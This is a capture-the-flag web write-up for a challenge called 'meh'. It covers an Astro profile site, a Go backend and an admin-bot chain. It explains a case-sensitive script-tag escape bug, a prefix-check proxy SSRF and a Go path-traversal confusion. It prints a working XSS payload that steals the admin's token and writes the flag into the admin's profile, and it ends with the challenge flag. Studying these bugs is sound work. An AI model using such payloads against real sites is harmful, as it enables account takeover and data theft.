# meh

**themCTF 2026** | Web | 831 pts

A small profile site: an Astro frontend, a Go API behind it, and a headless-browser bot that plays the role of an admin visiting whatever URL you give it. The whole chain starts from one tiny, easy-to-miss detail — Astro's own XSS filter only catches one letter-case of a closing tag — and from there it's a hop through a leaky proxy and a Go routing quirk to an admin-only endpoint. The nicest part: we never stood up a server to catch the flag. We had the admin's own profile page hand it back to us.

## Architecture

```
Browser ──► web (Astro, :4321)
              ├── /profile/:user   – renders stored "signature" via <script define:vars>
              ├── /flag            – admin-only, fetches a short-lived JWT from backend
              ├── /api/proxy       – proxies "api/observations/*" paths to backend
              └── /api/visit       ──► bot (puppeteer) – logs in as admin, visits any URL
                                          │
web ──────────────────────────────────────┘
  │
  └──► backend (Go, internal :8081, only reachable via /api/proxy)
         /api/generate-token   – header-gated (X-Session-Role: admin)
         /admin/flag           – JWT-gated, returns the flag
```

The backend is never exposed directly — the only door in is `web`'s proxy endpoint. That already tells you the shape of the exploit: whatever we do, it has to go *through* the frontend, and it has to look, from the backend's point of view, like a legitimate request.

## How we got there

The first thing worth noticing on a profile app like this is: anywhere user input gets echoed back into a page is worth a look for XSS (getting the victim's browser to run JavaScript we control). The profile "signature" field stood out because it's rendered straight into a `<script>` block — normally a dead end, since any framework worth using escapes `</script>` so you can't break out of it. So the natural next move was to test that escaping directly rather than assume it: try every capitalization of the closing tag and see which ones survive. One did.

## The Bugs

### 1. Astro `define:vars` XSS — a case-sensitive escape

`profile/[username].astro` renders the stored profile signature into a script block:

```astro
<script define:vars={{ handle: user.username, signature: user.signature }}>
  window.MehProfile = { handle, signature };
</script>
```

Astro's `defineScriptVars` helper serializes each value with `JSON.stringify()` and then tries to neutralize any embedded `</script>` with:

```js
value.replace(/<\/script>/g, "\x3C/script>")
```

The bug is that regex has no `i` flag, so it only matches the lowercase spelling. Browsers, however, close `<script>` tags regardless of case. So a signature containing `</SCRIPT>` (uppercase) sails straight through Astro's filter untouched, closes the real script tag early in the browser's eyes, and everything typed after it gets parsed as fresh HTML — which is exactly what an XSS payload needs.

Because the value also passes through `JSON.stringify` first, the payload has to survive *that* too: no literal `"` or `\` (so use single quotes, and write character classes like `[a-zA-Z0-9._-]` instead of `\w`), and the closing tag has to stay uppercase so the filter never notices it.

### 2. Proxy SSRF via a prefix check

`api/proxy.ts` guards access to the backend with one check:

```ts
if (!path.startsWith('api/observations/')) {
  return new Response('{"error":"Only observation API paths are allowed"}', { status: 403 });
}
```

This is a server-side request forgery (SSRF) waiting to happen: a prefix check only confirms a string *starts* with something safe, it says nothing about where the path actually ends up once directory traversal (`../`) segments are resolved. `api/observations/../../admin/flag` still starts with `api/observations/`, so it sails past the check — even though it doesn't actually point anywhere near the observations API.

### 3. Go backend path confusion

`main.go` compounds the problem by validating one version of the path but routing on another:

```go
if !strings.HasPrefix(originalPath, "/api/") {   // raw URI — still has /api/ prefix
    http.Error(w, ..., http.StatusForbidden)
    return
}
cleanPath := path.Clean(r.URL.Path)              // collapses ../..
switch cleanPath {
case "/admin/flag":
    ...
}
```

It checks the **raw** request URI for the `/api/` prefix, but then dispatches on the **cleaned** path — the version Go's `path.Clean` has already resolved by collapsing `..` segments. `/api/observations/../../admin/flag` passes the raw check (it still starts with `/api/`) and then gets cleaned down to `/admin/flag`, landing right on the admin-only route. Two checks that each look reasonable in isolation, but disagree on which version of the path is "real."

### 4. The admin token can only come from a real admin

`/admin/flag` requires a JSON Web Token (JWT — a signed credential proving who you are and what role you hold) carrying `role: admin`, signed with a server-side secret. The only legitimate way to get one is to load `/flag` as an authenticated admin, which asks the backend for `/api/generate-token` while sending `X-Session-Role: admin`. The secret isn't guessable on the live instance, so forging a token outright is off the table — the token has to come from an actual admin session. That's what the bot is for: it's scripted to log in as admin and visit any URL we hand it.

## Exploit

Put the four pieces together and the plan writes itself: get the admin bot to run our JavaScript, have that JavaScript read the bot's own admin token from `/flag`, use the proxy/path-confusion bug to reach `/admin/flag` with that token, and write the result somewhere we're allowed to look — the admin's own profile signature.

1. Register a normal account.
2. Set its `signature` (max 500 chars) to:

```html
</SCRIPT><script>fetch('/flag').then(r=>r.text()).then(h=>{let t=h.match(/data-token=.([a-zA-Z0-9._-]+)/)[1];return fetch('/api/proxy?path=api/observations/../../admin/flag&token='+encodeURIComponent(t))}).then(r=>r.text()).then(x=>{let f=new FormData();f.append('signature',x);fetch('/settings',{method:'POST',body:f})})</SCRIPT>
```

   This breaks out of the `define:vars` script block, fetches `/flag` (which only works because whoever loads this page is logged in as admin), pulls the short-lived token out of the page's `data-token="..."` attribute, feeds that token through the proxy path-confusion trick to reach `/admin/flag`, and finally `POST`s the returned flag JSON into the bot's own `/settings` — overwriting the admin's public signature with the flag.

3. Trigger the bot with `POST /api/visit`:

```json
{"url": "http://web:4321/profile/<our_username>"}
```

   (Using the internal Docker hostname makes sure the bot's admin session cookie actually applies when it visits.)

4. `GET /profile/admin` — the profile signature field now contains `{"flag":"THEM?!CTF{...}"}`.

No external callback server, no listener to stand up — the admin's own profile page becomes the exfil channel, since it's a page we could always read anyway.

## Flag

```
THEM?!CTF{an0ther_4noth3r_sh1t_ch4lleng3_f5bc552656c9a3d06c3f890}
```
